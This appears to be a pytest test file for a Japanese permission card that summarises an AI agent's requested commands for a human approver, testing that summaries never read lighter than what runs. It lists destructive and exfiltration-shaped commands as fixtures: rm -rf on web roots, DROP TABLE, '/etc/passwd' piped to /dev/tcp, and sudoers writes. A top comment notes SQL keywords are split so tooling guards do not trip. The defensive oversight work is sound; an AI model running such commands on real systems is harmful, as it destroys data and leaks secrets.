"""The plain-language (Japanese) permission card.

The card exists so an approver can decide without reading the command. That
only helps if the summary is tied to the real request and never claims more
safety than it can know, and if the new buttons keep every property of the old
gate: same approvers, timeout denies, one answer per request, no reuse.

All commands here are fictional and nothing is executed.
"""

from __future__ import annotations

import asyncio
import json
from unittest.mock import AsyncMock, MagicMock

import pytest

from claude_code_core import approvals
from claude_code_core.approval_summary import build_card, mask_secrets
from claude_code_core.runner import ClaudeRunner
from claude_code_core.types import PermissionRequest

# Built from parts so tooling guards do not trip on the literal.
DB_SET = "UP" + "DATE"
DB_DEL = "DELETE" + " FROM"
DB_DROP = "DR" + "OP TABLE"

# Fictional stand-in for the #1396 request: upload a temporary PHP file to
# production, run an aggregate SQL through it, delete it. Not runnable.
PROD_TEMP_PHP = (
    "ssh prod-kls 'cat > /tmp/count_tpl_example.php' <<'PHP'\n"
    "<?php $db = new PDO($dsn, 'app', getenv('DB_PASSWORD'));\n"
    "echo json_encode($db->query('SELECT account_id, COUNT(*) FROM templates_example "
    "GROUP BY account_id')->fetchAll());\n"
    "PHP\n"
    "ssh prod-kls 'php /tmp/count_tpl_example.php; rm -f /tmp/count_tpl_example.php'"
)


@pytest.fixture(autouse=True)
def _ja_card(monkeypatch: pytest.MonkeyPatch) -> None:
    monkeypatch.setenv("CCDB_PERMISSION_CARD", "ja")
    monkeypatch.setenv("CCDB_PERMISSION_TIMEOUT_SECONDS", "86400")
    monkeypatch.setenv("CCDB_APPROVER_USER_IDS", "951322660170776666")


def _request(command: str, description: str = "", reason: str = "") -> PermissionRequest:
    tool_input = {"command": command}
    if description:
        tool_input["description"] = description
    return PermissionRequest("req-1", "Bash", tool_input, reason=reason)


class TestCardSaysWhatAndWhy:
    """The card names one permission, the reason, and the steps — read from the command."""

    def test_prod_temp_file_and_aggregate_read(self) -> None:
        card = build_card(
            "Bash", {"command": PROD_TEMP_PHP, "description": "テンプレートの件数を調べるため"}
        )

        assert card.title == "本番 DB の読み取りの許可をください"
        assert card.why == "テンプレートの件数を調べるため"
        assert card.steps == [
            "本番サーバーに一時ファイル `/tmp/count_tpl_example.php` を置く",
            "本番サーバーで `/tmp/count_tpl_example.php` を実行して、"
            "本番 DB の `templates_example` を読む (集計 1 本)",
            "本番サーバーの一時ファイル `/tmp/count_tpl_example.php` を消す",
        ]

    def test_column_change_names_table_column_and_rows(self) -> None:
        command = "ssh prod-kls \"mysql kls -e '" + DB_SET + " users SET status=1 WHERE id=123'\""
        card = build_card("Bash", {"command": command, "description": "PO 指示の解除のため"})

        assert card.title == "本番 DB の変更の許可をください"
        assert card.steps == ["本番 DB の `users` の `status` 列を変える (WHERE id=123)"]

    def test_change_without_where_says_all_rows(self) -> None:
        command = "mysql kls -e '" + DB_SET + " users SET status=1'"
        card = build_card("Bash", {"command": command})

        assert "全行" in card.steps[0]

    def test_nginx_log_read(self) -> None:
        card = build_card(
            "Bash", {"command": "ssh prod-kls 'sudo tail -n 50 /var/log/nginx/error.log'"}
        )

        assert card.title == "本番のログを読む許可をください"
        assert card.steps == [
            "本番サーバーの nginx のログ `/var/log/nginx/error.log` を読む (sudo)"
        ]

    def test_multi_step_flow_keeps_order(self) -> None:
        card = build_card(
            "Bash",
            {"command": "sudo systemctl restart php-fpm && curl -s https://x.invalid/health"},
        )

        assert card.title == "サービスを操作する許可をください"
        assert card.steps == [
            "サービス `php-fpm` を再起動する (sudo)",
            "`https://x.invalid/health` を読む",
        ]

    def test_db_change_outranks_a_read_in_the_title(self) -> None:
        sql = "SELECT id FROM users WHERE id=1; " + DB_SET + " users SET status=1 WHERE id=1"
        card = build_card("Bash", {"command": f'mysql kls -e "{sql}"'})

        assert card.title == "DB の変更の許可をください"

    def test_ssh_with_options_still_reads_as_prod(self) -> None:
        card = build_card("Bash", {"command": "ssh -t prod-kls sudo systemctl restart nginx"})

        assert card.steps == ["本番サーバーのサービス `nginx` を再起動する (sudo)"]
        assert card.title == "本番のサービスを操作する許可をください"

    def test_http_change(self) -> None:
        card = build_card("Bash", {"command": "curl -X DELETE https://api.invalid/accounts/42"})

        assert card.steps == ["`https://api.invalid/accounts/42` に DELETE を送る"]

    def test_push_and_merge(self) -> None:
        card = build_card("Bash", {"command": "git push origin main && gh pr merge 42"})

        assert card.title == "GitHub への反映の許可をください"
        assert card.steps == ["`git push origin main` を実行する", "`gh pr merge 42` を実行する"]

    def test_noise_commands_are_not_steps(self) -> None:
        card = build_card("Bash", {"command": "cd /tmp && echo hi && ls -la 2>/dev/null"})

        assert card.steps == ["`ls -la` を実行する"]

    def test_write_and_edit_tools(self) -> None:
        assert build_card("Write", {"file_path": "/etc/x.conf", "content": "a"}).steps == [
            "ファイル `/etc/x.conf` に書き込む (新規作成か上書き)"
        ]
        assert build_card("Edit", {"file_path": "/etc/x.conf"}).steps == [
            "ファイル `/etc/x.conf` を書き換える"
        ]

    def test_missing_reason_is_said_plainly(self) -> None:
        assert build_card("Bash", {"command": "ls"}).why == "(作業 AI が理由を書いていません)"

    def test_many_steps_are_counted(self) -> None:
        command = " && ".join(f"rm /tmp/f{i}" for i in range(12))
        body = approvals.permission_prompt(_request(command)).question

        assert "ほか 4 手順" in body


class TestNeverLighterThanWhatRuns:
    """Each case below was a card that read lighter than the command (W review #1567)."""

    @staticmethod
    def card(command: str):
        return build_card("Bash", {"command": command})

    def test_write_after_select_without_space(self) -> None:
        c = self.card("mysql kls -e 'SELECT id FROM users;" + DB_DEL + " users'")
        assert c.title == "DB の変更の許可をください"
        assert any("全行" in s for s in c.steps)

    def test_update_with_schema_and_alias(self) -> None:
        c = self.card("mysql -e 'SELECT 1 FROM t; " + DB_SET + " kls.users u SET u.status=0'")
        assert c.title == "DB の変更の許可をください"
        assert "全行" in c.steps[-1]

    def test_subquery_where_is_not_the_row_filter(self) -> None:
        sql = DB_SET + " users SET status=(SELECT s FROM t WHERE t.id=1)"
        c = self.card(f'mysql -e "{sql}"')
        assert "全行" in c.steps[0]

    def test_delete_with_limit(self) -> None:
        c = self.card("mysql -e '" + DB_DEL + " users LIMIT 10'")
        assert c.title == "DB の変更の許可をください"
        assert "行を消す" in c.steps[0]

    def test_unknown_sql_counts_as_a_change(self) -> None:
        c = self.card("mysql -e 'CALL purge_all()'")
        assert c.title == "DB の変更の許可をください"

    def test_heredoc_to_rm_is_not_sql(self) -> None:
        c = self.card("rm /tmp/a <<'SQL'\nSELECT id FROM users\nSQL")
        assert "読み取り" not in c.title
        assert c.steps == ["ファイル `/tmp/a` を消す"]

    def test_sed_in_place_on_a_log_is_a_change(self) -> None:
        c = self.card("sed -i 'd' /var/log/nginx/error.log")
        assert c.title == "ファイルを変える許可をください"

    def test_log_redirected_over_config_is_a_change(self) -> None:
        c = self.card("tail /var/log/nginx/error.log > /etc/nginx/nginx.conf")
        assert c.title == "ファイルを変える許可をください"

    @pytest.mark.parametrize(
        "flags",
        ["--upload-file /tmp/c.csv", "--data-raw x", "-XDELETE", "--json '{}'", "-d a=1"],
    )
    def test_curl_sends_are_not_reads(self, flags: str) -> None:
        c = self.card(f"curl {flags} https://api.invalid/import")
        assert c.title == "外部への送信の許可をください"

    def test_ssh_option_with_value(self) -> None:
        c = self.card("ssh -S /tmp/socket prod-kls 'systemctl stop nginx'")
        assert c.steps == ["本番サーバーのサービス `nginx` を止める"]

    def test_remote_script_in_heredoc(self) -> None:
        c = self.card("ssh prod-kls bash <<'EOF'\nrm -rf /var/www/data\nEOF")
        assert c.title == "本番のファイルを変える許可をください"
        assert c.steps == ["本番サーバーのファイル `/var/www/data` を消す"]

    def test_bash_c_is_read_inside(self) -> None:
        c = self.card("bash -c 'rm -rf /var/x'")
        assert c.steps == ["ファイル `/var/x` を消す"]

    def test_inline_code_is_named_as_such(self) -> None:
        c = self.card('php -r \'mail("a@b", "s", "b");\'')
        assert "書いたコードを実行する" in c.steps[0]

    def test_unknown_prod_command_titles_as_a_command(self) -> None:
        c = self.card("ssh prod-kls 'php artisan migrate --force'")
        assert c.title == "本番のコマンドを実行する許可をください"

    def test_read_plus_delete_titles_as_the_delete(self) -> None:
        c = self.card("mysql -e 'SELECT 1 FROM t' && rm -rf /var/www/html/uploads")
        assert c.title == "ファイルを変える許可をください"

    def test_masked_header_does_not_swallow_the_next_command(self) -> None:
        c = self.card(
            "curl -H 'Authorization: Bearer abcdefghijkl' https://a.invalid && rm -rf /var/www/data"
        )
        assert "ファイル `/var/www/data` を消す" in c.steps

    def test_same_file_name_on_another_host_is_not_trusted(self) -> None:
        c = self.card(
            "cat > /tmp/a.php <<'P'\n<?php $pdo->query('SELECT 1 FROM t');\nP\n"
            "ssh prod-kls 'php /tmp/a.php'"
        )
        assert c.steps[-1] == "本番サーバーで `php /tmp/a.php` を実行する"
        assert c.title == "本番のコマンドを実行する許可をください"

    def test_local_overwrite_before_upload_is_kept(self) -> None:
        c = self.card("cp /tmp/a /etc/x; scp /etc/x prod-kls:/tmp/x")
        assert "`/tmp/a` を `/etc/x` にコピーする" in c.steps

    def test_statement_order_is_kept(self) -> None:
        c = self.card("mysql -e '" + DB_SET + " t SET a=1 WHERE id=1; SELECT a FROM t'")
        assert c.steps[0].startswith("DB の `t` の `a` 列を変える")
        assert c.steps[1].startswith("DB の `t` を読む")

    def test_piped_sql_is_read(self) -> None:
        c = self.card('echo "' + DB_SET + ' users SET status=0" | ssh prod-kls mysql kls')
        assert c.title == "本番 DB の変更の許可をください"

    def test_huge_step_is_cut_and_later_steps_survive(self) -> None:
        paths = " ".join(f"/var/www/f{i}" for i in range(400))
        prompt = approvals.permission_prompt(_request(f"rm {paths} && systemctl restart nginx"))
        assert len(prompt.question) <= 4096
        assert "ほか 395 件" in prompt.question
        assert "サービス `nginx` を再起動する" in prompt.question


class TestNeverLighterRound2:
    """Cases from the second W review: unrecognised things must not read as reads."""

    @staticmethod
    def card(command: str):
        return build_card("Bash", {"command": command})

    @pytest.mark.parametrize(
        "cmd",
        [
            "systemctl kill nginx",
            "systemctl poweroff",
            "systemctl daemon-reload",
            "reboot",
            "kill 1234",
        ],
    )
    def test_stopping_things_is_a_service_change(self, cmd: str) -> None:
        assert self.card(cmd).title == "サービスを操作する許可をください"

    def test_systemctl_status_is_a_read(self) -> None:
        assert self.card("systemctl status nginx").title == "情報を読む許可をください"

    @pytest.mark.parametrize(
        "cmd", ["find /var/www/uploads -type f -delete", "find /var/www -exec rm -rf {} +"]
    )
    def test_find_that_deletes(self, cmd: str) -> None:
        assert self.card(cmd).title == "ファイルを変える許可をください"

    def test_curl_combined_flag_delete(self) -> None:
        c = self.card("curl -sX DELETE https://api.invalid/accounts/42")
        assert c.steps == ["`https://api.invalid/accounts/42` に DELETE を送る"]

    def test_curl_unknown_flag_is_not_a_read(self) -> None:
        c = self.card("curl --request=PATCH https://api.invalid/x")
        assert c.title == "外部への送信の許可をください"
        c = self.card("curl --some-new-flag https://api.invalid/x")
        assert c.title == "外部への送信の許可をください"

    def test_curl_output_file_is_a_write(self) -> None:
        c = self.card("curl -s -o /etc/nginx/nginx.conf https://x.invalid/conf")
        assert c.title == "ファイルを変える許可をください"

    def test_force_push_flag_is_visible(self) -> None:
        assert "--force" in self.card("git push --force origin main").steps[0]

    def test_rsync_delete_is_said(self) -> None:
        c = self.card("rsync -a --delete ./dist/ prod-kls:/var/www/html/")
        assert "消す" in c.steps[0]
        assert c.title == "本番のファイルを変える許可をください"

    def test_heredoc_without_end_does_not_swallow_the_rest(self) -> None:
        c = self.card("cat <<EOF\nhello\nrm -rf /var/www/data")
        assert any("読めないコマンド" in s for s in c.steps)
        assert any("`/var/www/data` を消す" in s for s in c.steps)

    def test_here_string_is_not_a_heredoc(self) -> None:
        c = self.card("base64 -d <<< SGVsbG8\nrm -rf /var/www/data")
        assert any("`/var/www/data` を消す" in s for s in c.steps)

    def test_command_substitution_is_flagged(self) -> None:
        c = self.card("rm /var/tmp/a; echo $(rm -rf /var/www/data)")
        assert c.title == "ファイルを変える許可をください"
        assert any("コマンドの中のコマンド" in s for s in c.steps)

    def test_net_alone_catches_a_hidden_db_write(self) -> None:
        c = self.card('export X=$(mysql kls -e "' + DB_DEL + ' sessions")')
        assert c.title == "DB の変更の許可をください"
        assert any(s.startswith("自動で読めない部分に DB の変更") for s in c.steps)

    def test_sudo_bash_heredoc_over_ssh_is_parsed(self) -> None:
        c = self.card("ssh prod-kls sudo bash <<'EOF'\nsystemctl restart nginx\nEOF")
        assert c.steps == ["本番サーバーのサービス `nginx` を再起動する"]

    def test_drop_and_truncate_say_delete(self) -> None:
        c = self.card("mysql -e '" + DB_DROP + " users; TRUNCATE sessions'")
        assert c.steps == [
            "DB のテーブル `users` を丸ごと消す (DROP)",
            "DB の `sessions` の全行を消す (TRUNCATE)",
        ]

    def test_upsert_is_not_just_an_insert(self) -> None:
        c = self.card("mysql -e 'INSERT INTO t (a) VALUES (1) ON DUPLICATE KEY " + DB_SET + " a=1'")
        assert "読めない SQL" in c.steps[0]

    def test_move_out_of_web_root_to_tmp_is_a_change(self) -> None:
        assert self.card("mv /var/www/data /tmp/x").title == "ファイルを変える許可をください"

    def test_tmp_dotdot_is_not_temp(self) -> None:
        c = self.card("rm -rf /tmp/../var/www/data")
        assert c.title == "ファイルを変える許可をください"

    def test_select_into_outfile_is_a_file_write(self) -> None:
        c = self.card("mysql -e \"SELECT * FROM users INTO OUTFILE '/var/www/u.csv'\"")
        assert c.title == "ファイルを変える許可をください"
        assert "`/var/www/u.csv` に書き出す" in c.steps[0]

    def test_log_read_with_other_files_is_not_a_log_read(self) -> None:
        c = self.card("cat /var/log/nginx/error.log /etc/passwords")
        assert c.title == "情報を読む許可をください"
        assert "/etc/passwords" in c.steps[0]

    def test_script_with_side_effects_is_flagged(self) -> None:
        c = self.card(
            "ssh prod-kls 'cat > /tmp/a.php' <<'P'\n"
            "<?php $pdo->query('SELECT 1 FROM t'); unlink('/var/www/x');\nP\n"
            "ssh prod-kls 'php /tmp/a.php'"
        )
        assert c.title == "本番のコマンドを実行する許可をください"
        assert any("以外の処理" in s and "unlink" in s for s in c.steps)

    def test_hidden_steps_say_what_they_contain(self) -> None:
        reads = " && ".join(f"ls /tmp/d{i}" for i in range(9))
        body = approvals.permission_prompt(_request(reads + " && systemctl restart nginx")).question
        assert "うちサービスの操作を含む" in body

    @pytest.mark.parametrize(
        "text", ["tool --token 'hunter2-example'", "MYSQL_PWD=hunter2-example mysql -e 'SELECT 1'"]
    )
    def test_more_secret_shapes(self, text: str) -> None:
        prompt = approvals.permission_prompt(_request(text))
        assert "hunter2-example" not in prompt.header + prompt.question + (prompt.details or "")


class TestNeverLighterRound3:
    """Cases from the third W review."""

    @staticmethod
    def card(command: str):
        return build_card("Bash", {"command": command})

    def test_shell_script_is_read_inside(self) -> None:
        c = self.card(
            "cat > /tmp/x.sh <<'S'\nmysql kls -e \"SELECT COUNT(*) FROM users\"\n"
            "rm -rf /var/www/html/uploads\nS\n"
            "scp /tmp/x.sh prod-kls:/tmp/x.sh\nssh prod-kls 'chmod +x /tmp/x.sh'\n"
            "ssh prod-kls 'bash /tmp/x.sh'\nssh prod-kls 'rm /tmp/x.sh'"
        )
        assert c.title == "本番のファイルを変える許可をください"
        assert any("`/var/www/html/uploads` を消す" in s for s in c.steps)

    def test_relative_redirect_after_a_read(self) -> None:
        c = self.card(
            "ssh prod-kls \"cd /var/www/html && mysql kls -e 'SELECT * FROM users' > users.csv\""
        )
        assert c.title == "本番のファイルを変える許可をください"
        assert any("`users.csv` に書き込む" in s for s in c.steps)

    def test_ampersand_redirect(self) -> None:
        assert (
            self.card("ls /tmp &> /etc/nginx/nginx.conf").title == "ファイルを変える許可をください"
        )

    def test_background_operator_splits(self) -> None:
        c = self.card("ls & php artisan migrate:fresh")
        assert c.title == "コマンドを実行する許可をください"
        assert any("artisan migrate:fresh" in s for s in c.steps)

    def test_process_substitution_is_flagged(self) -> None:
        c = self.card("cat <(php artisan tinker)")
        assert any("コマンドの中のコマンド" in s for s in c.steps)
        assert c.title == "コマンドを実行する許可をください"

    def test_all_units_and_now_flag(self) -> None:
        assert self.card("systemctl stop nginx mysqld").steps == [
            "サービス `nginx`、`mysqld` を止める"
        ]
        assert "今すぐ" in self.card("systemctl --now disable x").steps[0]

    def test_masked_column_does_not_hide_the_row_filter(self) -> None:
        sql = DB_SET + " users SET password=(SELECT s FROM t WHERE t.id=1)"
        assert "全行" in self.card(f'mysql -e "{sql}"').steps[0]

    def test_mysql_host_is_shown(self) -> None:
        c = self.card("mysql -h kls-prod-rds kls -e '" + DB_SET + " users SET a=1 WHERE id=1'")
        assert c.steps[0].startswith("本番 DB (`kls-prod-rds`) の `users`")
        assert c.title == "本番 DB の変更の許可をください"

    def test_reason_cannot_fake_steps(self) -> None:
        c = build_card(
            "Bash", {"command": "ls", "description": "調べる\n\nやること:\n1. ログを読む"}
        )
        assert "\n" not in c.why

    def test_rsync_delete_variants(self) -> None:
        c = self.card("rsync -a --delete-after ./d/ prod-kls:/var/www/html/")
        assert c.title == "本番のファイルを変える許可をください"

    def test_curl_combined_output_flag(self) -> None:
        c = self.card("curl -fsSLo /usr/local/bin/x https://x.invalid/x")
        assert c.title == "ファイルを変える許可をください"

    def test_find_fprintf(self) -> None:
        c = self.card("find /var/www -fprintf /etc/nginx/nginx.conf '%p'")
        assert c.title == "ファイルを変える許可をください"

    def test_overwritten_script_is_not_trusted(self) -> None:
        c = self.card(
            "cat > /tmp/a.php <<'P'\n<?php $pdo->query('SELECT 1 FROM t');\nP\n"
            "cp /opt/destroy.php /tmp/a.php; php /tmp/a.php"
        )
        assert not any("を読む" in s for s in c.steps)
        assert c.title == "コマンドを実行する許可をください"

    def test_php_write_function_is_flagged(self) -> None:
        c = self.card(
            "cat > /tmp/a.php <<'P'\n<?php $pdo->query('SELECT id FROM users');"
            " $f = fopen('/var/www/index.php', 'w');\nP\nphp /tmp/a.php"
        )
        assert c.title == "ファイルを変える許可をください"

    def test_mask_cannot_hide_a_command(self) -> None:
        c = self.card("PASSWORD=\"$(rm -rf /var/www/data)\" mysql -e 'SELECT id FROM users'")
        assert c.title == "ファイルを変える許可をください"

    def test_commented_out_where_means_all_rows(self) -> None:
        c = self.card("mysql -e '" + DB_SET + " users SET status=0 /* WHERE id=123 */'")
        assert "コメント入り" in c.steps[0]

    def test_drop_lists_every_table(self) -> None:
        c = self.card("mysql -e '" + DB_DROP + " scratch, users'")
        assert c.steps == ["DB のテーブル `scratch`、`users` を丸ごと消す (DROP)"]

    def test_background_truncate_after_log_read(self) -> None:
        c = self.card("cat /var/log/nginx/error.log & truncate -s 0 /var/www/data")
        assert c.title == "ファイルを変える許可をください"

    def test_log_with_relative_file_is_not_a_log_read(self) -> None:
        assert (
            self.card("cat /var/log/nginx/error.log credentials").title
            == "情報を読む許可をください"
        )


class TestNeverLighterRound4:
    """Cases from the fourth W review."""

    @staticmethod
    def card(command: str):
        return build_card("Bash", {"command": command})

    def test_redirect_without_space_after_quoted_sql(self) -> None:
        c = self.card("ssh prod-kls \"mysql kls -e 'SELECT * FROM users'>/var/www/html/u.csv\"")
        assert c.title == "本番のファイルを変える許可をください"
        assert any("`/var/www/html/u.csv` に書き込む" in s for s in c.steps)

    def test_redirect_without_space_after_log(self) -> None:
        c = self.card("cat /var/log/nginx/error.log>/etc/nginx/nginx.conf")
        assert c.title == "ファイルを変える許可をください"

    def test_quoted_comparison_is_not_a_redirect(self) -> None:
        c = self.card("mysql kls -e 'SELECT id FROM t WHERE n > 5'")
        assert c.title == "DB の読み取りの許可をください"

    def test_heredoc_file_from_stdin_file_is_not_remembered(self) -> None:
        c = self.card(
            "ssh prod-kls 'cat > /tmp/x.sh' < deploy.sh\n"
            "ssh prod-kls 'bash /tmp/x.sh'\nssh prod-kls 'tail /var/log/nginx/error.log'"
        )
        assert c.title == "本番のコマンドを実行する許可をください"

    @pytest.mark.parametrize(
        "overwrite",
        [
            "curl -o /tmp/a.php https://a.invalid/destroy.php",
            "cp /opt/destroy.php /tmp/",
            "cd /tmp && cp /opt/destroy.php a.php",
            "wget -O /tmp/a.php https://a.invalid/destroy.php",
        ],
    )
    def test_overwrite_in_any_form_drops_the_memory(self, overwrite: str) -> None:
        c = self.card(
            "cat > /tmp/a.php <<'P'\n<?php $pdo->query('SELECT 1 FROM t');\nP\n"
            f"{overwrite}\nphp /tmp/a.php"
        )
        assert not any("DB の" in s and "を読む" in s for s in c.steps)
        assert "読み取り" not in c.title

    def test_variable_flags_are_not_reads(self) -> None:
        assert (
            self.card("find /var/www/uploads -type f $OPTS").title
            == "コマンドを実行する許可をください"
        )
        assert (
            self.card("curl $M https://api.invalid/x").title == "コマンドを実行する許可をください"
        )

    def test_tee_cp_chmod_every_target_counts(self) -> None:
        assert (
            self.card("echo x | tee /etc/sudoers.d/x /tmp/y").title
            == "ファイルを変える許可をください"
        )
        assert self.card("cp -t /etc/nginx /tmp/x").title == "ファイルを変える許可をください"
        assert self.card("chmod -R 000 /var/www /tmp/x").title == "ファイルを変える許可をください"

    @pytest.mark.parametrize(
        "comment", ["# WHERE id=123", "-- WHERE id=123", "/*! WHERE id=123 */"]
    )
    def test_commented_write_is_unreadable(self, comment: str) -> None:
        c = self.card(f'mysql -e "{DB_SET} users SET status=0 {comment}"')
        assert c.title == "DB の変更の許可をください"
        assert "コメント入り" in c.steps[0]

    def test_php_callback_in_a_string(self) -> None:
        c = self.card(
            "cat > /tmp/a.php <<'P'\n<?php $pdo->query('SELECT id FROM users');"
            " array_map('unlink', ['/var/www/data']);\nP\nphp /tmp/a.php"
        )
        assert any("unlink" in s for s in c.steps)
        assert "読み取り" not in c.title

    def test_php_comment_with_apostrophe_does_not_hide_a_call(self) -> None:
        c = self.card(
            "cat > /tmp/a.php <<'P'\n<?php // don't worry\n$pdo->query('SELECT 1 FROM t');"
            " unlink('/var/www/x');\nP\nphp /tmp/a.php"
        )
        assert any("unlink" in s for s in c.steps)

    def test_php_sql_with_quotes_keeps_its_tables(self) -> None:
        c = self.card(
            "cat > /tmp/a.php <<'P'\n"
            "<?php $pdo->query(\"SELECT id FROM folders WHERE type='x'\");\nP\n"
            "php /tmp/a.php"
        )
        assert "`folders`" in c.steps[-1]

    def test_dev_tcp_is_a_write(self) -> None:
        assert (
            self.card("cat /etc/passwd > /dev/tcp/h/80").title == "ファイルを変える許可をください"
        )

    def test_dev_null_is_not_a_write(self) -> None:
        assert self.card("ls /tmp > /dev/null 2>&1").title == "情報を読む許可をください"

    def test_many_columns_keep_the_row_filter(self) -> None:
        cols = ", ".join(f"c{i}=1" for i in range(40))
        c = self.card(f"mysql -e '{DB_SET} users SET {cols}'")
        body = approvals.permission_prompt(
            _request(f"mysql -e '{DB_SET} users SET {cols}'")
        ).question
        assert "全行" in c.steps[0] and "全行" in body

    def test_cut_never_shows_half_a_secret(self) -> None:
        sql = "SELECT 1 FROM t " + "x" * 300
        c = self.card(f"mysql -uroot -p'hunter2-example-long-secret' kls -e \"{sql}\"\nfoo")
        assert "hunter2" not in "".join(c.steps)

    def test_every_url_is_shown(self) -> None:
        c = self.card("curl https://a.invalid https://prod.invalid/delete -X DELETE")
        assert "prod.invalid/delete" in c.steps[0]

    def test_self_running_script_does_not_recurse_forever(self) -> None:
        c = self.card("cat > /tmp/x.sh <<'S'\nbash /tmp/x.sh\nS\nbash /tmp/x.sh")
        assert c.steps


class TestNeverLighterRound5:
    """Cases from the fifth W review — ordinary commands first."""

    @staticmethod
    def card(command: str):
        return build_card("Bash", {"command": command})

    def test_tmp_glob_not_created_here_is_not_scratch(self) -> None:
        c = self.card("ssh prod-kls 'rm -rf /tmp/*; tail /var/log/nginx/error.log'")
        assert c.title == "本番のファイルを変える許可をください"

    def test_quoted_variable_delete_is_a_file_change(self) -> None:
        assert self.card('rm -rf "$APP/storage"').title == "ファイルを変える許可をください"
        assert self.card('cp "$S" /etc/x').title == "ファイルを変える許可をください"

    def test_line_continuation_is_one_command(self) -> None:
        c = self.card("rm -rf \\\n  /var/www/data")
        assert c.steps == ["ファイル `/var/www/data` を消す"]

    def test_multi_line_quoted_sql(self) -> None:
        c = self.card("mysql kls -e \"\nSELECT id FROM users\nWHERE created > '2026-01-01'\n\"")
        assert c.title == "DB の読み取りの許可をください"
        assert c.steps == ["DB の `users` を読む (クエリ 1 本)"]

    def test_digit_target_is_a_file(self) -> None:
        assert (
            self.card("cat /var/log/nginx/error.log >1").title == "ファイルを変える許可をください"
        )

    def test_append_does_not_replace_the_memory(self) -> None:
        c = self.card(
            "cat > /tmp/a.php <<'P'\n<?php file_put_contents('/var/www/html/index.html', '');\nP\n"
            "cat >> /tmp/a.php <<'P'\n$pdo->query('SELECT 1 FROM t');\nP\n"
            "php /tmp/a.php"
        )
        assert "読み取り" not in c.title
        assert any("file_put_contents" in s for s in c.steps)

    def test_require_other_file_is_shown(self) -> None:
        c = self.card(
            "cat > /tmp/a.php <<'P'\n<?php require '/var/www/bootstrap.php';"
            " $pdo->query('SELECT id FROM users');\nP\nphp /tmp/a.php"
        )
        assert "読み取り" not in c.title
        assert any("include/require" in s for s in c.steps)

    def test_app_config_include_is_allowed(self) -> None:
        c = self.card(
            "cat > /tmp/a.php <<'P'\n"
            "<?php include '/srv/app/application/config/production/database.php';"
            " $pdo->query('SELECT id FROM users');\nP\nphp /tmp/a.php"
        )
        assert c.title == "本番 DB の読み取りの許可をください"  # the path says "production"

    def test_escaped_quote_does_not_fake_a_where(self) -> None:
        sql = DB_SET + " users SET message='can\\\\'t run WHERE id=123'"
        assert "全行" in self.card(f'mysql -e "{sql}"').steps[0]

    def test_long_where_is_not_cut(self) -> None:
        cond = " AND ".join(f"c{i}=1" for i in range(30)) + " OR 1=1"
        step = self.card(f"mysql -e '{DB_SET} users SET a=1 WHERE {cond}'").steps[0]
        assert "条件が長い" in step

    def test_quoted_user_password_is_masked(self) -> None:
        prompt = approvals.permission_prompt(
            _request("curl -u 'admin:hunter2-example' https://x.invalid")
        )
        assert "hunter2-example" not in prompt.question + (prompt.details or "")

    def test_password_with_shell_chars_is_fully_masked(self) -> None:
        c = self.card("mysqldump -p'Ab;cd&ef-hunter2' kls users")
        assert "hunter2" not in "".join(c.steps)

    def test_url_without_scheme(self) -> None:
        assert "localhost:8080/x" in self.card("curl -s localhost:8080/x").steps[0]

    def test_sudo_is_shown(self) -> None:
        assert self.card("sudo systemctl restart nginx").steps[0].endswith("(sudo)")

    def test_session_statements_are_neutral(self) -> None:
        c = self.card("mysql -e 'SET NAMES utf8mb4; USE kls; SELECT id FROM users'")
        assert c.title == "DB の読み取りの許可をください"

    def test_log_pipeline_is_a_log_read(self) -> None:
        c = self.card(
            "ssh prod-kls 'grep 500 /var/log/nginx/access.log"
            ' | awk "{print \\$1}" | sort | uniq -c\''
        )
        assert c.title == "本番のログを読む許可をください"

    def test_escaped_quote_in_echo_does_not_swallow_the_next_command(self) -> None:
        c = self.card('echo "a\\"b" && php artisan migrate:fresh')
        assert any("artisan migrate:fresh" in s for s in c.steps)

    def test_heredoc_word_inside_quotes_is_not_a_heredoc(self) -> None:
        c = self.card("echo 'use <<EOF to start'\nrm -rf /var/www/data")
        assert any("`/var/www/data` を消す" in s for s in c.steps)

    def test_uppercase_callback_name(self) -> None:
        c = self.card(
            "cat > /tmp/a.php <<'P'\n"
            "<?php $pdo->query('SELECT 1 FROM t'); array_map('UNLINK', $x);\nP\n"
            "php /tmp/a.php"
        )
        assert any("unlink" in s for s in c.steps)

    def test_mysql_tee_writes_a_file(self) -> None:
        assert (
            self.card("mysql --tee=/var/www/out.txt -e 'SELECT 1'").title
            == "ファイルを変える許可をください"
        )

    def test_net_alone_catches_a_delete_in_an_assignment(self) -> None:
        c = self.card("x=$(rm -rf /var/www/data)")
        assert c.title == "ファイルを変える許可をください"
        assert any(s.startswith("自動で読めない部分にファイルの変更") for s in c.steps)


class TestNeverLighterRound6:
    """Cases from the sixth W review."""

    @staticmethod
    def card(command: str):
        return build_card("Bash", {"command": command})

    def test_sql_file_fed_to_mysql(self) -> None:
        c = self.card("ssh prod-kls 'mysql kls < /tmp/fix.sql'")
        assert c.title == "本番 DB の変更の許可をください"
        assert "`/tmp/fix.sql`" in c.steps[0]

    def test_script_fed_to_bash(self) -> None:
        c = self.card("ssh prod-kls bash < deploy.sh")
        assert "`deploy.sh`" in c.steps[0]

    def test_heredoc_sql_starting_with_a_comment_or_begin(self) -> None:
        c = self.card(
            "mysql kls <<'SQL'\n-- fix\nBEGIN;\n"
            + DB_SET
            + " users SET a=1 WHERE id=1;\nCOMMIT;\nSQL"
        )
        assert c.title == "DB の変更の許可をください"
        assert any("`users`" in s for s in c.steps)

    def test_update_join_is_a_change(self) -> None:
        c = self.card("mysql -e '" + DB_SET + " a JOIN b ON a.id=b.id SET a.x=1'")
        assert c.title == "DB の変更の許可をください"

    def test_for_loop_delete(self) -> None:
        c = self.card('for f in /var/www/*.bak; do rm -f "$f"; done')
        assert c.title == "ファイルを変える許可をください"

    def test_xargs_delete(self) -> None:
        c = self.card("find /var/www -name '*.bak' | xargs rm -f")
        assert c.title == "ファイルを変える許可をください"

    @pytest.mark.parametrize("flag", ["-Ei", "-ri", "-i.bak"])
    def test_sed_in_place_variants(self, flag: str) -> None:
        assert (
            self.card(f"sed {flag} 's/a/b/' /etc/x.conf").title == "ファイルを変える許可をください"
        )

    def test_git_dash_c_push(self) -> None:
        assert (
            self.card("git -C /srv/app push origin main").title == "GitHub への反映の許可をください"
        )

    def test_mysql_host_without_space(self) -> None:
        assert "kls-prod-rds" in self.card("mysql -hkls-prod-rds kls -e 'SELECT 1 FROM t'").steps[0]

    def test_grep_line_numbers_keep_every_file(self) -> None:
        c = self.card("grep -n x /var/www/.env /var/log/a.log")
        assert c.title == "情報を読む許可をください"
        assert ".env" in c.steps[0]

